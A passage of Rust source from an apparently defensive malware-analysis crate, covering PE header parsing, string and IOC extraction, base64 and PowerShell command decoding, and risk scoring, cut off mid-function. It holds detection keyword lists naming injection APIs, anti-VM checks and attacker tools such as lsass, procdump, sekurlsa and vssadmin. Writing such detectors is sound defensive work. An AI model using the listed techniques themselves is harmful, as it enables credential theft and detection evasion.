#![forbid(unsafe_code)]

pub mod export;
pub mod rules;

pub use export::{
    defang_indicator, render_all_soc_artifacts, render_attack_navigator_layer,
    render_defanged_iocs, render_iocs_json, render_markdown_summary, render_misp_event,
    render_sigma_rule, render_stix_bundle, render_yara_rule,
};

use kinedex_protocol::{EventKind, TelemetryEvent, encode_hex};
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::collections::BTreeSet;
use std::path::Path;

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PeSectionInfo {
    pub name: String,
    pub virtual_size: u32,
    pub raw_size: u32,
    pub entropy: f64,
    pub executable: bool,
    pub writable: bool,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PeImportDll {
    pub dll: String,
    pub functions: Vec<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PeRichEntry {
    pub prod_id: u16,
    pub build_id: u16,
    pub count: u32,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PeVersionInfo {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub company_name: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub file_description: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub original_filename: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub product_name: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub file_version: Option<String>,
}

impl PeVersionInfo {
    pub fn is_empty(&self) -> bool {
        self.company_name.is_none()
            && self.file_description.is_none()
            && self.original_filename.is_none()
            && self.product_name.is_none()
            && self.file_version.is_none()
    }
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PeMetadata {
    pub is_pe: bool,
    pub arch: String,
    pub is_dll: bool,
    pub subsystem: String,
    pub file_entropy: f64,
    pub high_entropy_packed_hint: bool,
    pub sections: Vec<PeSectionInfo>,
    #[serde(default)]
    pub compile_timestamp: Option<u32>,
    #[serde(default)]
    pub pdb_path: Option<String>,
    #[serde(default)]
    pub imports: Vec<PeImportDll>,
    #[serde(default)]
    pub import_hash: Option<String>,
    #[serde(default)]
    pub export_dll_name: Option<String>,
    #[serde(default)]
    pub exports: Vec<String>,
    #[serde(default)]
    pub has_authenticode: bool,
    #[serde(default)]
    pub overlay_bytes: u64,
    #[serde(default)]
    pub overlay_entropy: f64,
    #[serde(default)]
    pub rich_hash: Option<String>,
    #[serde(default)]
    pub rich_entries: Vec<PeRichEntry>,
    #[serde(default)]
    pub has_tls_callbacks: bool,
    #[serde(default)]
    pub packer_sections: Vec<String>,
    #[serde(default)]
    pub timestomp_hint: Option<String>,
    #[serde(default)]
    pub version_info: Option<PeVersionInfo>,
    #[serde(default)]
    pub is_dotnet: bool,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum Severity {
    Info,
    Low,
    Medium,
    High,
    Critical,
}

impl Severity {
    pub fn label(self) -> &'static str {
        match self {
            Self::Info => "INFO",
            Self::Low => "LOW",
            Self::Medium => "MEDIUM",
            Self::High => "HIGH",
            Self::Critical => "CRITICAL",
        }
    }

    pub fn weight(self) -> u8 {
        match self {
            Self::Info => 0,
            Self::Low => 10,
            Self::Medium => 20,
            Self::High => 30,
            Self::Critical => 45,
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct BehavioralFinding {
    pub rule_id: String,
    pub title: String,
    pub mitre_technique: String,
    pub severity: Severity,
    pub evidence: Vec<String>,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ExtractedIocs {
    pub domains: Vec<String>,
    pub network_endpoints: Vec<String>,
    pub dropped_files: Vec<String>,
    pub registry_keys: Vec<String>,
    pub commands: Vec<String>,
    #[serde(default)]
    pub http_requests: Vec<String>,
    #[serde(default)]
    pub ja3_hashes: Vec<String>,
    #[serde(default)]
    pub mutexes_and_pipes: Vec<String>,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct StaticIndicators {
    pub suspicious_apis: Vec<String>,
    pub urls: Vec<String>,
    pub notable_strings: Vec<String>,
    #[serde(default)]
    pub decoded_payloads: Vec<String>,
    #[serde(default)]
    pub crypto_constants: Vec<String>,
    #[serde(default)]
    pub mutex_and_pipe_hints: Vec<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct DecodedPayload {
    pub source: String,
    pub encoded_preview: String,
    pub decoded_text: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct QuarantinedArtifact {
    pub file_name: String,
    pub guest_path: String,
    pub sha256: String,
    pub size_bytes: u64,
    pub quarantine_rel_path: String,
}

const SUSPICIOUS_API_KEYWORDS: &[&str] = &[
    "VirtualAlloc",
    "VirtualAllocEx",
    "WriteProcessMemory",
    "CreateRemoteThread",
    "NtUnmapViewOfSection",
    "SetWindowsHookEx",
    "OpenProcess",
    "GetProcAddress",
    "LoadLibrary",
    "WinHttpOpen",
    "InternetOpen",
    "URLDownloadToFile",
    "CryptEncrypt",
    "BCryptEncrypt",
    "RegSetValueEx",
    "ShellExecute",
    "CreateProcess",
    "IsDebuggerPresent",
];

const HIGH_SIGNAL_OFFENSIVE_APIS: &[&str] = &[
    "VirtualAllocEx",
    "WriteProcessMemory",
    "CreateRemoteThread",
    "NtUnmapViewOfSection",
    "SetWindowsHookEx",
    "URLDownloadToFile",
    "CryptEncrypt",
    "BCryptEncrypt",
];

const ANTI_VM_EVASION_INDICATORS: &[&str] = &[
    "VBoxService",
    "VBoxGuest",
    "SbieDll.dll",
    "vmtoolsd.exe",
    "VMwareService",
    "WINE_GET_UNIX_FILE_NAME",
    "QEMU HARDDISK",
    "CheckRemoteDebuggerPresent",
    "NtQueryInformationProcess",
    "NtSetInformationThread",
    "AddVectoredExceptionHandler",
];

const PRIORITY_KEYWORDS: &[&str] = &[
    "vssadmin",
    "wbadmin",
    "bcdedit",
    "powershell",
    "pwsh",
    "cmd.exe",
    "certutil",
    "mshta",
    "rundll32",
    "regsvr32",
    "bitsadmin",
    "schtasks",
    "set-mppreference",
    "disablerealtimemonitoring",
    "currentversion\\run",
    "lsass",
    "procdump",
    "sekurlsa",
    "wevtutil",
];

/// Case-insensitive ASCII substring search without heap allocations.
pub fn bytes_contain_ascii_ci(haystack: &[u8], needle_lower: &[u8]) -> bool {
    if needle_lower.is_empty() {
        return true;
    }
    if haystack.len() < needle_lower.len() {
        return false;
    }
    haystack
        .windows(needle_lower.len())
        .any(|w| w.eq_ignore_ascii_case(needle_lower))
}

/// Extract lowercase hostname from an HTTP(S) URL.
pub fn extract_url_host(url: &str) -> Option<String> {
    let lower = url.to_ascii_lowercase();
    let rest = lower
        .strip_prefix("http://")
        .or_else(|| lower.strip_prefix("https://"))?;
    let authority = rest.split(['/', '?', '#']).next().unwrap_or("");
    let host_port = authority.rsplit('@').next().unwrap_or("");
    let host = if let Some(stripped) = host_port.strip_prefix('[') {
        stripped.split(']').next().unwrap_or("")
    } else {
        host_port.split(':').next().unwrap_or("")
    };
    let trimmed = host.trim_matches('.');
    if trimmed.is_empty() {
        None
    } else {
        Some(trimmed.to_string())
    }
}

/// Filter known benign compiler, runtime, and code-signing URLs to avoid false positives.
pub fn is_benign_toolchain_url(url: &str) -> bool {
    let Some(host) = extract_url_host(url) else {
        return true;
    };
    let benign_hosts = [
        "localhost",
        "127.0.0.1",
        "rust-lang.org",
        "microsoft.com",
        "digicert.com",
        "verisign.com",
    ];
    if benign_hosts
        .iter()
        .any(|b| host == *b || host.ends_with(&format!(".{b}")))
    {
        return true;
    }
    let lower = url.to_ascii_lowercase();
    (host == "github.com" || host == "www.github.com") && lower.contains("github.com/rust-lang")
}

struct IndicatorCollector {
    suspicious_apis: BTreeSet<String>,
    urls: BTreeSet<String>,
    priority_strings: BTreeSet<String>,
    general_strings: BTreeSet<String>,
    decoded_payloads: BTreeSet<String>,
    mutex_and_pipe_hints: BTreeSet<String>,
}

impl IndicatorCollector {
    fn new() -> Self {
        Self {
            suspicious_apis: BTreeSet::new(),
            urls: BTreeSet::new(),
            priority_strings: BTreeSet::new(),
            general_strings: BTreeSet::new(),
            decoded_payloads: BTreeSet::new(),
            mutex_and_pipe_hints: BTreeSet::new(),
        }
    }

    fn ingest(&mut self, buf: &[u8]) {
        let Ok(s) = std::str::from_utf8(buf) else {
            return;
        };
        let mut is_priority = false;
        let prev_mutex_len = self.mutex_and_pipe_hints.len();
        if prev_mutex_len < 32 {
            extract_mutex_and_pipe_tokens(s, &mut self.mutex_and_pipe_hints);
            if self.mutex_and_pipe_hints.len() > prev_mutex_len {
                is_priority = true;
            }
        }
        for &api in SUSPICIOUS_API_KEYWORDS {
            if s.contains(api) {
                self.suspicious_apis.insert(api.to_string());
                is_priority = true;
            }
        }
        let has_url =
            bytes_contain_ascii_ci(buf, b"http://") || bytes_contain_ascii_ci(buf, b"https://");
        if has_url {
            is_priority = true;
            for token in s.split_whitespace() {
                let tb = token.as_bytes();
                let pos = find_ascii_ci(tb, b"https://").or_else(|| find_ascii_ci(tb, b"http://"));
                if let Some(idx) = pos {
                    let candidate = token[idx..].trim_end_matches(['"', '\'', ')', ']', ';', ',']);
                    if candidate.len() > 8 && self.urls.len() < 64 {
                        self.urls.insert(candidate.to_string());
                    }
                }
            }
        }
        if self.decoded_payloads.len() < 16 {
            for token in s.split(|c: char| {
                c.is_whitespace() || matches!(c, '"' | '\'' | ';' | ',' | ')' | '(')
            }) {
                if token.len() >= 24
                    && token.len() <= 256
                    && token
                        .bytes()
                        .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'='))
                    && let Some(raw) = decode_base64(token)
                    && let Some(decoded) = decode_utf16le_or_utf8_text(&raw)
                {
                    let lower = decoded.to_ascii_lowercase();
                    const B64_HINTS: &[&str] = &[
                        "http://",
                        "https://",
                        "powershell",
                        "cmd.exe",
                        "iex",
                        "invoke-",
                        "download",
                        "virtualalloc",
                    ];
                    if B64_HINTS.iter().any(|h| lower.contains(h)) {
                        is_priority = true;
                        let preview = &token[..token.len().min(32)];
                        self.decoded_payloads
                            .insert(format!("{preview} -> {decoded}"));
                        if self.decoded_payloads.len() >= 16 {
                            break;
                        }
                    }
                }
            }
        }
        if !is_priority {
            is_priority = PRIORITY_KEYWORDS
                .iter()
                .any(|kw| bytes_contain_ascii_ci(buf, kw.as_bytes()));
        }
        if is_priority {
            if self.priority_strings.len() < 120 {
                self.priority_strings.insert(s.to_string());
            }
        } else if self.general_strings.len() < 200
            && buf.iter().filter(|b| b.is_ascii_alphanumeric()).count() >= 3
        {
            self.general_strings.insert(s.to_string());
        }
    }
}

/// Safe pure-Rust RFC 4648 Base64 decoder (ignores ASCII whitespace, capped at 16 KiB input).
pub fn decode_base64(input: &str) -> Option<Vec<u8>> {
    let filtered: Vec<u8> = input
        .bytes()
        .filter(|b| !b.is_ascii_whitespace())
        .take(16_385)
        .collect();
    if filtered.is_empty() || filtered.len() > 16_384 || !filtered.len().is_multiple_of(4) {
        return None;
    }
    let val = |b: u8| -> Option<u8> {
        match b {
            b'A'..=b'Z' => Some(b - b'A'),
            b'a'..=b'z' => Some(b - b'a' + 26),
            b'0'..=b'9' => Some(b - b'0' + 52),
            b'+' => Some(62),
            b'/' => Some(63),
            _ => None,
        }
    };
    let chunks = filtered.as_chunks::<4>().0;
    let total_chunks = chunks.len();
    let mut out = Vec::with_capacity(total_chunks * 3);
    for (idx, chunk) in chunks.iter().enumerate() {
        let is_last = idx + 1 == total_chunks;
        let pad = chunk.iter().filter(|&&b| b == b'=').count();
        if pad > 0 && (!is_last || pad > 2) {
            return None;
        }
        if !is_last && chunk.contains(&b'=') {
            return None;
        }
        let a = val(chunk[0])?;
        let b = val(chunk[1])?;
        let c = if chunk[2] == b'=' {
            if chunk[3] != b'=' {
                return None;
            }
            0
        } else {
            val(chunk[2])?
        };
        let d = if chunk[3] == b'=' { 0 } else { val(chunk[3])? };
        let triple =
            (u32::from(a) << 18) | (u32::from(b) << 12) | (u32::from(c) << 6) | u32::from(d);
        out.push(((triple >> 16) & 0xff) as u8);
        if chunk[2] != b'=' {
            out.push(((triple >> 8) & 0xff) as u8);
        }
        if chunk[3] != b'=' {
            out.push((triple & 0xff) as u8);
        }
    }
    Some(out)
}

fn decode_utf16le_or_utf8_text(bytes: &[u8]) -> Option<String> {
    let raw = if bytes.len() >= 4 && bytes.len().is_multiple_of(2) {
        let zeros = bytes.iter().skip(1).step_by(2).filter(|&&b| b == 0).count();
        let pairs = bytes.len() / 2;
        if zeros * 2 >= pairs {
            let units: Vec<u16> = bytes
                .as_chunks::<2>()
                .0
                .iter()
                .map(|p| u16::from_le_bytes(*p))
                .collect();
            String::from_utf16(&units).ok()?
        } else {
            std::str::from_utf8(bytes).ok()?.to_string()
        }
    } else {
        std::str::from_utf8(bytes).ok()?.to_string()
    };

    let cleaned = raw
        .trim_matches(|c: char| c.is_whitespace() || c == '\0')
        .replace(['\r', '\n', '\0'], " ");
    let trimmed = cleaned.trim();
    let total = trimmed.chars().count();
    if total < 3 {
        return None;
    }
    let printable = trimmed
        .chars()
        .filter(|&c| !c.is_control() || c == '\t')
        .count();
    if printable * 100 < total * 85 {
        return None;
    }
    Some(trimmed.chars().take(240).collect())
}

/// Automatically decode Base64-encoded PowerShell `-EncodedCommand` / `-enc` payloads from telemetry.
pub fn decode_encoded_commands(events: &[TelemetryEvent]) -> Vec<DecodedPayload> {
    let mut seen = BTreeSet::new();
    let mut out = Vec::new();
    for ev in events {
        if ev.kind != EventKind::ProcessStart {
            continue;
        }
        let tokens: Vec<&str> = ev.detail.split_whitespace().collect();
        for pair in tokens.windows(2) {
            let flag = pair[0].to_ascii_lowercase();
            let flag_match = matches!(
                flag.as_str(),
                "-encodedcommand" | "/encodedcommand" | "-enc" | "-ec" | "-e"
            );
            if !flag_match {
                continue;
            }
            let payload = pair[1].trim_matches(|c: char| matches!(c, '"' | '\''));
            if payload.len() < 8 {
                continue;
            }
            if let Some(raw) = decode_base64(payload)
                && let Some(decoded_text) = decode_utf16le_or_utf8_text(&raw)
                && seen.insert((payload.to_string(), decoded_text.clone()))
            {
                let encoded_preview: String = payload.chars().take(48).collect();
                out.push(DecodedPayload {
                    source: "powershell-encoded-command".to_string(),
                    encoded_preview,
                    decoded_text,
                });
            }
        }
    }
    out
}

fn find_ascii_ci(haystack: &[u8], needle_lower: &[u8]) -> Option<usize> {
    if haystack.len() < needle_lower.len() {
        return None;
    }
    haystack
        .windows(needle_lower.len())
        .position(|w| w.eq_ignore_ascii_case(needle_lower))
}

/// Detect embedded cryptographic S-boxes and stream cipher constants safely (excludes PDB files).
pub fn detect_crypto_constants(bytes: &[u8]) -> Vec<String> {
    if bytes.len() < 32 || bytes.starts_with(b"Microsoft C/C++ MSF") {
        return Vec::new();
    }
    const AES_FWD_SBOX: [u8; 16] = [
        0x63, 0x7c, 0x77, 0x7b, 0xf2, 0x6b, 0x6f, 0xc5, 0x30, 0x01, 0x67, 0x2b, 0xfe, 0xd7, 0xab,
        0x76,
    ];
    const AES_INV_SBOX: [u8; 16] = [
        0x52, 0x09, 0x6a, 0xd5, 0x30, 0x36, 0xa5, 0x38, 0xbf, 0x40, 0xa3, 0x9e, 0x81, 0xf3, 0xd7,
        0xfb,
    ];
    const SHA256_IV_LE: [u8; 8] = [0x67, 0xe6, 0x09, 0x6a, 0x85, 0xae, 0x67, 0xbb];
    const SHA256_K_LE: [u8; 8] = [0x98, 0x2f, 0x8a, 0x42, 0x91, 0x44, 0x37, 0x71];

    let slice = &bytes[..bytes.len().min(4 * 1024 * 1024)];
    let contains = |pat: &[u8]| slice.windows(pat.len()).any(|w| w == pat);
    let mut hits = Vec::new();
    if contains(&AES_FWD_SBOX) {
        hits.push("AES Forward S-Box (Rijndael)".to_string());
    }
    if contains(&AES_INV_SBOX) {
        hits.push("AES Inverse S-Box".to_string());
    }
    if contains(b"expand 32-byte k") || contains(b"expand 16-byte k") {
        hits.push("ChaCha20 / Salsa20 Stream Cipher Constant".to_string());
    }
    if contains(&SHA256_IV_LE) || contains(&SHA256_K_LE) {
        hits.push("SHA-256 Constants".to_string());
    }
    hits
}

fn extract_mutex_and_pipe_tokens(text: &str, out: &mut BTreeSet<String>) {
    const BENIGN_NS_PREFIXES: &[&str] = &[
        "temp",
        "microsoft",
        "windows",
        "appdata",
        "program",
        "packages",
        "roaming",
        "cache",
        "low",
        "settings",
        "winstation",
        "session",
        "user",
        "local",
        "service",
        "assembly",
        "rust",
        "base",
        "sm",
        "known",
        "nls",
        "cor",
    ];
    for raw in text.split_whitespace() {
        let tok = raw.trim_matches(|c: char| matches!(c, '"' | '\'' | ',' | ';' | ')' | '('));
        let lower = tok.to_ascii_lowercase();
        if let Some(pos) = lower.find("\\\\.\\pipe\\") {
            let candidate = &tok[pos..];
            let suffix = &candidate[9..];
            if suffix.len() >= 3
                && suffix.len() <= 64
                && suffix
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.'))
            {
                out.insert(candidate.to_string());
            }
            continue;
        }
        if let Some(suffix) = tok
            .strip_prefix("Global\\")
            .or_else(|| tok.strip_prefix("Local\\"))
        {
            let suffix_lower = suffix.to_ascii_lowercase();
            if suffix.len() >= 5
                && suffix.len() <= 64
                && !BENIGN_NS_PREFIXES
                    .iter()
                    .any(|p| suffix_lower.starts_with(p))
                && suffix
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.'))
            {
                out.insert(tok.to_string());
            }
        }
    }
}

/// Extract printable ASCII and UTF-16LE strings across the full sample (up to 4 MiB) and match Win32 APIs & URLs.
pub fn extract_static_indicators(bytes: &[u8]) -> StaticIndicators {
    let slice = &bytes[..bytes.len().min(4 * 1024 * 1024)];
    let is_pdb = bytes.starts_with(b"Microsoft C/C++ MSF");
    let mut collector = IndicatorCollector::new();

    // Printable ASCII sequences >= 5 chars
    let mut cur = Vec::with_capacity(256);
    for &b in slice {
        if (0x20..=0x7e).contains(&b) {
            if cur.len() < 256 {
                cur.push(b);
            }
        } else {
            if cur.len() >= 5 {
                collector.ingest(&cur);
            }
            cur.clear();
        }
    }
    if cur.len() >= 5 {
        collector.ingest(&cur);
    }

    // Printable UTF-16LE sequences >= 5 chars at both even and odd alignments.
    for start_offset in [0usize, 1usize] {
        if let Some(aligned) = slice.get(start_offset..) {
            let mut u16_cur = Vec::with_capacity(256);
            for pair in aligned.as_chunks::<2>().0 {
                if (0x20..=0x7e).contains(&pair[0]) && pair[1] == 0 {
                    if u16_cur.len() < 256 {
                        u16_cur.push(pair[0]);
                    }
                } else {
                    if u16_cur.len() >= 5 {
                        collector.ingest(&u16_cur);
                    }
                    u16_cur.clear();
                }
            }
            if u16_cur.len() >= 5 {
                collector.ingest(&u16_cur);
            }
        }
    }

    let mut notable_strings = Vec::with_capacity(200);
    for s in collector.priority_strings {
        if notable_strings.len() >= 200 {
            break;
        }
        notable_strings.push(s);
    }
    for s in collector.general_strings {
        if notable_strings.len() >= 200 {
            break;
        }
        if !notable_strings.contains(&s) {
            notable_strings.push(s);
        }
    }

    StaticIndicators {
        suspicious_apis: collector.suspicious_apis.into_iter().collect(),
        urls: collector.urls.into_iter().collect(),
        notable_strings,
        decoded_payloads: collector.decoded_payloads.into_iter().collect(),
        crypto_constants: if is_pdb {
            Vec::new()
        } else {
            detect_crypto_constants(bytes)
        },
        mutex_and_pipe_hints: if is_pdb {
            Vec::new()
        } else {
            collector.mutex_and_pipe_hints.into_iter().collect()
        },
    }
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct SuiteCorrelation {
    pub asphdex_score: Option<u32>,
    pub asphdex_verdict: Option<String>,
    #[serde(default)]
    pub asphdex_yara_hits: Vec<String>,
    pub banshee_ioc_count: usize,
    pub sha256_verified: bool,
    pub combined_score: u8,
    pub combined_verdict: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct KillChainStage {
    pub tactic: String,
    pub finding_count: usize,
    pub max_severity: Severity,
    pub techniques: Vec<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ScoreContribution {
    pub rule_id: String,
    pub category: String,
    pub severity: Severity,
    pub weight: u8,
    pub mitre_technique: String,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct AnalysisReport {
    pub case_id: String,
    pub sample_sha256: String,
    pub sample_size_bytes: usize,
    pub risk_score: u8,
    pub verdict: String,
    pub static_pe: Option<PeMetadata>,
    pub findings: Vec<BehavioralFinding>,
    pub iocs: ExtractedIocs,
    pub total_events: usize,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub suite_correlation: Option<SuiteCorrelation>,
    #[serde(default)]
    pub screenshots: Vec<String>,
    #[serde(default)]
    pub decoded_commands: Vec<DecodedPayload>,
    #[serde(default)]
    pub quarantined_artifacts: Vec<QuarantinedArtifact>,
    #[serde(default)]
    pub tags: Vec<String>,
    #[serde(default)]
    pub kill_chain: Vec<KillChainStage>,
    #[serde(default)]
    pub score_breakdown: Vec<ScoreContribution>,
}

impl AnalysisReport {
    /// Attach quarantined dropped artifacts and refresh capability tags cleanly.
    pub fn attach_quarantined_artifacts(&mut self, artifacts: Vec<QuarantinedArtifact>) {
        self.quarantined_artifacts = artifacts;
        if !self.quarantined_artifacts.is_empty() && !self.tags.iter().any(|t| t == "dropper") {
            self.tags.push("dropper".to_string());
            self.tags.sort();
            self.tags.dedup();
        }
    }
}

pub fn verdict_for_score(score: u8) -> String {
    match score {
        70..=100 => "Yüksek Riskli / Şüpheli Davranış",
        35..=69 => "Orta Riskli / İncelenmeli",
        1..=34 => "Düşük Riskli Sinyal",
        _ => "Belirgin Kötücül Sinyal Yok",
    }
    .to_string()
}

pub fn compute_suite_correlation(
    dynamic_score: u8,
    asphdex_score: Option<u32>,
    asphdex_verdict: Option<String>,
    asphdex_yara_hits: Vec<String>,
    banshee_ioc_count: usize,
    sha256_verified: bool,
) -> SuiteCorrelation {
    let stat_score = asphdex_score.unwrap_or(0).min(100) as u8;
    let mut combined = u16::from(dynamic_score.max(stat_score));
    if !asphdex_yara_hits.is_empty() {
        combined += 15;
    }
    if banshee_ioc_count > 0 && dynamic_score < 100 {
        combined += 5;
    }
    let combined_score = combined.min(100) as u8;
    SuiteCorrelation {
        asphdex_score,
        asphdex_verdict,
        asphdex_yara_hits,
        banshee_ioc_count,
        sha256_verified,
        combined_score,
        combined_verdict: verdict_for_score(combined_score),
    }
}

/// Compute Shannon entropy (0.0..=8.0) of arbitrary byte buffer safely.
pub fn shannon_entropy(bytes: &[u8]) -> f64 {
    if bytes.is_empty() {
        return 0.0;
    }
    let mut counts = [0usize; 256];
    for &b in bytes {
        counts[b as usize] += 1;
    }
    let len = bytes.len() as f64;
    let mut entropy = 0.0;
    for &count in &counts {
        if count > 0 {
            let p = count as f64 / len;
            entropy -= p * p.log2();
        }
    }
    entropy
}

/// Format COFF PE `TimeDateStamp` into a human-readable UTC string with raw hex.
pub fn format_pe_timestamp(ts: u32) -> String {
    if let Ok(dt) = time::OffsetDateTime::from_unix_timestamp(ts as i64)
        && let Ok(formatted) = dt.format(&time::format_description::well_known::Rfc3339)
    {
        return format!("{formatted} (0x{ts:08x})");
    }
    format!("0x{ts:08x}")
}

struct RawSectionSpan {
    virtual_address: u32,
    raw_size: u32,
    raw_ptr: u32,
}

/// Pure safe bounds-checked Windows PE header/section/IAT inspector (never executes bytes).
pub fn inspect_pe_bytes(bytes: &[u8]) -> PeMetadata {
    let file_entropy = shannon_entropy(bytes);
    let non_pe = PeMetadata {
        is_pe: false,
        arch: "non-pe".to_string(),
        is_dll: false,
        subsystem: "unknown".to_string(),
        file_entropy,
        high_entropy_packed_hint: file_entropy >= 7.2,
        sections: Vec::new(),
        compile_timestamp: None,
        pdb_path: None,
        imports: Vec::new(),
        import_hash: None,
        export_dll_name: None,
        exports: Vec::new(),
        has_authenticode: false,
        overlay_bytes: 0,
        overlay_entropy: 0.0,
        rich_hash: None,
        rich_entries: Vec::new(),
        has_tls_callbacks: false,
        packer_sections: Vec::new(),
        timestomp_hint: None,
        version_info: None,
        is_dotnet: false,
    };

    if bytes.len() < 64 || &bytes[0..2] != b"MZ" {
        return non_pe;
    }

    let Some(pe_off_raw) = read_u32_le(bytes, 0x3c) else {
        return non_pe;
    };
    let pe_off = pe_off_raw as usize;
    if pe_off.checked_add(24).is_none_or(|end| end > bytes.len())
        || &bytes[pe_off..pe_off + 4] != b"PE\0\0"
    {
        return non_pe;
    }

    let coff_off = pe_off + 4;
    let machine = read_u16_le(bytes, coff_off).unwrap_or(0);
    let num_sections = read_u16_le(bytes, coff_off + 2).unwrap_or(0) as usize;
    let compile_timestamp = read_u32_le(bytes, coff_off + 4).filter(|&ts| ts != 0);
    let opt_size = read_u16_le(bytes, coff_off + 16).unwrap_or(0) as usize;
    let characteristics = read_u16_le(bytes, coff_off + 18).unwrap_or(0);

    let arch = match machine {
        0x014c => "x86 (32-bit)".to_string(),
        0x8664 => "x64 (64-bit)".to_string(),
        0xaa64 => "ARM64".to_string(),
        other => format!("unknown(0x{other:04x})"),
    };
    let is_dll = (characteristics & 0x2000) != 0;

    let opt_off = coff_off + 20;
    let opt_magic = read_u16_le(bytes, opt_off);
    let is_pe32_plus = opt_magic == Some(0x20b);
    let subsystem_offset = match opt_magic {
        Some(0x10b) | Some(0x20b) => Some(opt_off + 68),
        _ => None,
    };
    let subsystem_code = subsystem_offset
        .and_then(|off| read_u16_le(bytes, off))
        .unwrap_or(0);
    let subsystem = match subsystem_code {
        1 => "Native".to_string(),
        2 => "Windows GUI".to_string(),
        3 => "Windows CUI (Console)".to_string(),
        other => format!("Subsystem({other})"),
    };

    let dd_layout = match opt_magic {
        Some(0x10b) => Some((opt_off + 96, read_u32_le(bytes, opt_off + 92).unwrap_or(0))),
        Some(0x20b) => Some((
            opt_off + 112,
            read_u32_le(bytes, opt_off + 108).unwrap_or(0),
        )),
        _ => None,
    };
    let size_of_headers = read_u32_le(bytes, opt_off + 60).unwrap_or(0);

    let Some(sec_table_off) = opt_off.checked_add(opt_size) else {
        return non_pe;
    };

    // Cap section iteration to avoid malformed header amplification.
    let capped_sections = num_sections.min(96);
    let mut sections = Vec::with_capacity(capped_sections);
    let mut spans = Vec::with_capacity(capped_sections);
    for i in 0..capped_sections {
        let Some(off) = sec_table_off.checked_add(i * 40) else {
            break;
        };
        if off + 40 > bytes.len() {
            break;
        }
        let name_bytes = &bytes[off..off + 8];
        let name = String::from_utf8_lossy(name_bytes)
            .trim_end_matches('\0')
            .to_string();
        let virtual_size = read_u32_le(bytes, off + 8).unwrap_or(0);
        let virtual_address = read_u32_le(bytes, off + 12).unwrap_or(0);
        let raw_size = read_u32_le(bytes, off + 16).unwrap_or(0);
        let raw_ptr = read_u32_le(bytes, off + 20).unwrap_or(0);
        let sec_chars = read_u32_le(bytes, off + 36).unwrap_or(0);

        let raw_ptr_usize = raw_ptr as usize;
        let sec_entropy = if raw_size > 0 && raw_ptr_usize < bytes.len() {
            let end = raw_ptr_usize
                .saturating_add(raw_size as usize)
                .min(bytes.len());
            shannon_entropy(&bytes[raw_ptr_usize..end])
        } else {
            0.0
        };

        spans.push(RawSectionSpan {
            virtual_address,
            raw_size,
            raw_ptr,
        });
        sections.push(PeSectionInfo {
            name,
            virtual_size,
            raw_size,
            entropy: sec_entropy,
            executable: (sec_chars & 0x2000_0000) != 0,
            writable: (sec_chars & 0x8000_0000) != 0,
        });
    }

    let header_limit = if size_of_headers > 0 {
        size_of_headers
    } else {
        spans
            .iter()
            .filter(|s| s.virtual_address > 0)
            .map(|s| s.virtual_address)
            .min()
            .unwrap_or(bytes.len() as u32)
    };

    let opt_end = sec_table_off.min(bytes.len());
    let imports = if let Some((dd_base, num_dd)) = dd_layout
        && num_dd >= 2
        && dd_base + 16 <= opt_end
    {
        match read_u32_le(bytes, dd_base + 8) {
            Some(import_rva) if import_rva != 0 => {
                parse_imports(bytes, &spans, header_limit, import_rva, is_pe32_plus)
            }
            _ => Vec::new(),
        }
    } else {
        Vec::new()
    };

    let pdb_path = parse_pdb_path(bytes, &spans, header_limit, dd_layout, opt_end);
    let (export_dll_name, exports) = if let Some((dd_base, num_dd)) = dd_layout
        && num_dd >= 1
        && dd_base + 8 <= opt_end
    {
        match read_u32_le(bytes, dd_base) {
            Some(export_rva) if export_rva != 0 => {
                parse_exports(bytes, &spans, header_limit, export_rva)
            }
            _ => (None, Vec::new()),
        }
    } else {
        (None, Vec::new())
    };
    let has_authenticode = if let Some((dd_base, num_dd)) = dd_layout
        && num_dd >= 5
        && dd_base + 40 <= opt_end
    {
        let cert_off = read_u32_le(bytes, dd_base + 32).unwrap_or(0) as usize;
        let cert_size = read_u32_le(bytes, dd_base + 36).unwrap_or(0);
        cert_off != 0 && cert_size > 0 && cert_off < bytes.len()
    } else {
        false
    };
    let max_section_end = spans
        .iter()
